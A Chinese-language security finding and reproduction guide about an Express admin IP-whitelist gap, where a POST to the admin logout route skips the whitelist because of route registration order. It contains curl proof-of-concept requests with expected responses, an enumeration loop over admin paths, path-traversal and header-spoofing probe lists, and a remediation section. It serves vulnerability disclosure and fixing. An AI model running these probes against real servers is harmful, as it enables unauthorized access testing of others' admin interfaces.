# Express 管理面 IP 白名单门的「方法轴」覆盖缺口（router.use() 注册顺序缺陷）

## 0. 一句话
管理前缀整批 GET 恒 403 IP_NOT_ALLOWED，**不等于**门覆盖完整。Express 中 IP 白名单常写成 `router.use(ipWhitelist)` 之后才逐条注册路由；若某条路由（典型是无状态的 `auth/logout`）被注册在该 `use()` 之前、或挂在另一个 router 上，则「同一路径只改方法」即 403 → 200，匿名可达。

## 1. 前置条件
- 零账号、零 Cookie、零 Token（匿名）。
- 目标形态：nginx 静态层 + Express 后端（响应头 `x-powered-by: Express`，错误体为 `{"success":false,"error":{"code":"..."}}` 风格）。
- 出口 IP **不在**管理员白名单内 —— 在名单内看不到 403，本条不成立。
- `curl --noproxy '*'` 直连。走本地/平台代理会改变源 IP，403/200 判定漂移且不可复现。
- 串行 ≥1.5s，别并发（管理前缀通常有频率侧信道）。

## 2. 决定性三步（照抄可复现）

### 2.1 基线：同路径 GET 应被门拦住
```bash
curl -sk --noproxy '*' -D - https://<HOST>/api/admin/auth/logout
```
期望：
```
HTTP/2 403
content-length: 89
etag: W/"59-U1Ba8yQ7REfs49LejdloUe4fxrA"

{"success":false,"error":{"code":"IP_NOT_ALLOWED","message":"管理后台 IP 非预期"}}
```

### 2.2 漏洞本体：同一个 URL 只改方法
```bash
curl -sk --noproxy '*' -X POST \
  -H 'Content-Type: application/json' -d '{}' \
  -D - https://<HOST>/api/admin/auth/logout
```
期望：
```
HTTP/2 200
content-type: application/json; charset=utf-8
content-length: 35
x-powered-by: Express
set-cookie: tg_admin_session=; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=0
etag: W/"23-Uj3s+NKFoCk2OMNSEAP8LtOhpxU"

{"success":true,"data":{"ok":true}}
```
**判据：同路径、同分钟、仅方法不同**，403 → 200 且服务端主动下发 `Max-Age=0` 的 Set-Cookie ⇒ 该路由不在 ipWhitelist 之后。

### 2.3 对照：同前缀的数据面路由仍须被拦
```bash
curl -sk --noproxy '*' -X POST \
  -H 'Content-Type: application/json' -d '{}' \
  -D - https://<HOST>/api/admin/wallet/credit
```
期望仍是 403 / 89B / 同一 etag。若这条也 200，问题就不是「单条路由漏挂门」，级别要重估。

## 3. 批量判别：方法轴矩阵（40 路径 × GET/POST）
```bash
H=https://<HOST>
for p in \
  auth/login auth/logout auth/refresh auth/token auth/refresh-token auth/me auth/profile \
  auth/captcha auth/verify auth/2fa auth/otp auth/session auth/sessions auth/status auth/check \
  auth/ping auth/whoami auth/current \
  users users/1 orders deposits deposits/1 withdrawals \
  wallet wallet/collect wallet/adjust wallet/credit balance ledger credit grant adjust \
  settle approve review stats dashboard settings config audit logs roles permissions \
  finance report export health ping version csrf login-config bootstrap setup init ; do
  for m in GET POST; do
    if [ "$m" = POST ]; then
      out=$(curl -sk --noproxy '*' -X POST -H 'Content-Type: application/json' -d '{}' \
            -o /tmp/b -D /tmp/h -w '%{http_code} %{size_download}' "$H/api/admin/$p")
    else
      out=$(curl -sk --noproxy '*' -o /tmp/b -D /tmp/h -w '%{http_code} %{size_download}' "$H/api/admin/$p")
    fi
    echo "$p $m -> $out | $(head -c 70 /tmp/b | tr -d '\n')"
    sleep 1.5
  done
done
```
判据：整批里出现**唯一非 403 的格子**（本例即 `POST auth/logout`）就是缺口。其余 79 格恒 403/89B/同一 etag。

排除项（别当命中）：
- `/api/adminx`、`/api/admin-api`、`/api/administrator` → Express 404 `Cannot GET/POST`（149~157B），是路由名不匹配，不是门放行。
- `OPTIONS` → 204，那是 CORS 预检，对全路径都 204，不是路由 oracle。
- 大写变体 `/api/ADMIN/auth/logout` 命中同一预门路由时，**只说明后端路由层缺口，不说明该 vhost 的 nginx 遮罩被绕过**（见 §5）。

## 4. 命中后必须立刻收紧影响边界（不做这一步就会误报成「管理面失守」）
1. **参数敏感性**：`userId=1 / userId=all / all=true / adminId=1 / token=abc / uid=1 / clearAll=true`，JSON 与 form-urlencoded 双通道各发一遍。若响应零差分（同 200/同长度/同 Set-Cookie）⇒ handler 不读任何参数，只清「调用者自己的」cookie，**不构成他人会话吊销 / 会话 DoS**。
2. **方法边界**：`PUT / DELETE` 是否仍 403；`HEAD` 是否仍 403；`OPTIONS` 204 不算。只有 POST 挂预门路由时，缺口就是「单路径 + 单方法」。
3. **可否扩散**：大小写（`/api/ADMIN/wallet/credit`）、`//`、`./`、`x/../`、`%2f`、`%2e%2e` 能否让 `wallet/credit`、`deposits`、`approve`、`settle` 也命中预门路由。全 403 ⇒ 不能升级为管理面可达。
4. **数据面快照**：用自有账号在该路由前后各取 2~3 次快照（balanceCents / frozenBalanceCents / version / ledger items / deposits items），确认零变化。
5. 结论口径：只泄露「管理路由可达性 + 会话 Cookie 名与属性（如 `tg_admin_session`，Path=/; Secure; HttpOnly; SameSite=Lax）」，不是凭据泄露、不是管理会话取得。

## 5. 双 vhost 复现（证明是后端路由层缺陷，不是某个 nginx 配置的偶发）
- `app.<domain>`：`/api/admin/*` 正常返回应用层 403 JSON。
- `api.<domain>`（同 IP）：小写 `/api/admin/` 被 nginx 遮罩成 404 / 548B（与无 SNI 直连源站同形态）；**大写变体** `/api/ADMIN/auth/logout` 穿透遮罩后同样 200/35B/同一 Set-Cookie。
→ 说明缺口在 Express 路由注册层，两个 vhost 共用同一后端；不要把它记成「nginx 大小写绕过」。

## 6. 阴性排除：转发头伪造不是竞争解释
对受门路径做 14 种转发头（`X-Forwarded-For` / `X-Real-IP` / `X-Client-IP` / `True-Client-IP` / `CF-Connecting-IP` / `Fastly-Client-IP` / `X-Cluster-Client-IP` / `X-Originating-IP` / `Forwarded: for=` / `X-Forwarded-Host` / `X-Forwarded-Proto` / `X-Original-URL` / `X-Rewrite-URL` / `X-Forwarded-Prefix`）× 取值 `127.0.0.1` / `::1` / `10.0.0.1` / 目标自身 IP，再加重复头、逗号链、大小写混写、首尾空格、`localhost`、8 头组合 —— **全部恒 403**。
原始协议层：HTTP/1.0 → 403（仍进门）；无 Host + HTTP/1.1 → nginx 400/552B；absolute-URI → 403；HTTP/1.0 无 Host → 302 默认 vhost；TLS 无 SNI 直连 IP → nginx 404/548B。
→ 门取 **TCP 对端 IP**，不消费任何客户端头；缺口与方法轴/注册顺序有关，与头伪造无关。**之后别再在转发头上投入**。

## 7. 常见失败原因
- 走代理或 `--noproxy '*'` 漏加：出口 IP 变了，200 可能变 403，无法复现。
- POST 发空体（`Content-Length: 0`）：部分边缘会回 `SSL UNEXPECTED_EOF` 或直接 403 假象，务必发 `{}`。
- 只按 GET 枚举整批路径就宣布「门完整」—— 本条漏洞正是这样被漏了整轮。
- 把 `OPTIONS 204` 当路由存在 oracle；把 `/api/adminx` 的 404 当门放行。
- 把「POST 200 清了自己的 cookie」当成「可注销任意管理员」—— 必须做 §4.1 参数敏感性。
- 历史判据复用要小心：旧事实「37/37 大小写变体全 403」是在**未覆盖 auth/logout 这条路径**的旧 build 上得出的，直接复用会得出相反结论；把该路径纳入矩阵后必须重新测。

## 8. 修复口径
把 ipWhitelist 从「依赖每条路由的注册位置」改为：
- 在 admin router 的**最顶部**一次性 `router.use(ipWhitelist)`（置于所有路由之前），或
- 在 app 级对 `/^\/api\/admin(\/|$)/` 做 path 级统一拦截，不依赖路由注册顺序；
- 并加一条回归测试：对 admin 前缀下**每个路径 × 每个方法**断言匿名请求一律 403。